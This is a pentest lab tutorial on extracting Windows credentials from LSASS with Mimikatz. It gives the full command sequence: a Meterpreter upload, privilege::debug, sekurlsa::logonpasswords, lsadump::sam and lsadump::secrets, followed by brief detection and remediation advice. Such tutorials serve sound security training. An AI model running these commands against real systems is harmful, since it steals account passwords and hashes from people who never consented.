---
description: >-
  Extract and validate cleartext credentials from LSASS logon sessions with
  Mimikatz in an authorized lab.
icon: key
---

# Cleartext Passwords with Mimikatz

Mimikatz can inspect LSASS logon sessions. Some sessions expose reusable passwords alongside NTLM hashes and Kerberos material.

## Prerequisites

Use an elevated Administrator or SYSTEM shell. The account needs permission to access LSASS. Modern Windows protections, including Credential Guard, can prevent credential recovery.

## 1. Confirm the current access level

First, check the Meterpreter session identity.

```
getuid
```

Open a Windows command shell and confirm the user and enabled privileges.

```
shell
whoami
whoami /priv
```

Continue only when the session is Administrator, SYSTEM, or otherwise has LSASS access. `SeDebugPrivilege` is commonly required.

## 2. Choose a writable target directory

Use `C:\Users\Public` in the lab. It is writable and easy to reference from an elevated shell.

```cmd
mkdir C:\Users\Public\Tools
dir C:\Users\Public\Tools
```

Return to Meterpreter with `Ctrl+C` if needed.

## 3. Transfer Mimikatz

From a Meterpreter session, upload the executable to the target.

```
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe C:\\Users\\Public\\Tools\\mimikatz.exe
```

Meterpreter reports the destination path after a successful upload. Verify it from the Windows shell.

```cmd
dir C:\Users\Public\Tools\mimikatz.exe
```

<figure><img src="../../.gitbook/assets/image (2927).png" alt="Uploading Mimikatz to a Windows target"><figcaption><p>Transfer Mimikatz to a writable directory on the target.</p></figcaption></figure>

## 4. Start Mimikatz as Administrator

Open an elevated Windows command prompt. Move to the directory containing the executable.

```cmd
cd /d C:\Users\Public\Tools
dir
```

Run the executable.

```cmd
mimikatz.exe
```

Enable the debug privilege. A successful result reports `Privilege '20' OK`.

```
privilege::debug
```

If the privilege request fails, return to the previous step. The shell lacks sufficient rights or a security control blocks access.

## 5. Run the complete lab command sequence

The following sequence shows the commands used from an existing Meterpreter session through to cleartext credential review.

```
meterpreter > upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe C:\Users\Public\Tools\mimikatz.exe
meterpreter > shell
C:\> cd /d C:\Users\Public\Tools
C:\Users\Public\Tools> mimikatz.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
mimikatz # exit
```

Run each command separately. Check the output before continuing to the next command.

<figure><img src="../../.gitbook/assets/image (2928).png" alt="Mimikatz commands used to extract SAM secrets, LSA secrets, and logon-session credentials"><figcaption><p>Run Mimikatz commands from the Mimikatz prompt after starting the executable.</p></figcaption></figure>

## 6. Inspect LSASS logon sessions

Run the following command to enumerate credentials held in LSASS.

```
sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (2930).png" alt="Mimikatz output showing extracted logon-session credentials"><figcaption><p>Review each logon session for account details and credential material.</p></figcaption></figure>

## 7. Review each logon session

Read the output one session at a time. Start with entries that have an interactive, remote-interactive, or service logon type. The relevant fields are:

* `Username` and `Domain` identify the account.
* `NTLM` contains a password hash, not the password itself.
* `Password` contains a cleartext value only when Windows keeps one available.

A `(null)` password field is normal. It means that session did not expose a cleartext password. Do not treat an NTLM hash as a cleartext credential.

## 8. Extract other Windows secrets

The lab also uses the following commands to collect local account hashes and LSA secrets.

```
lsadump::sam
lsadump::secrets
```

`lsadump::sam` returns local NTLM hashes. `lsadump::secrets` returns LSA secret material. Neither command guarantees a cleartext password.

## 9. Record and validate the finding

Record the account, domain, logon type, and credential material. Validate the result only within the agreed assessment scope. Exit Mimikatz when finished.

```
exit
```

## Detection and remediation

Enable Credential Guard where supported. Restrict local administrator access and monitor LSASS access attempts. Keep Windows patched and avoid configurations that retain WDigest cleartext credentials.
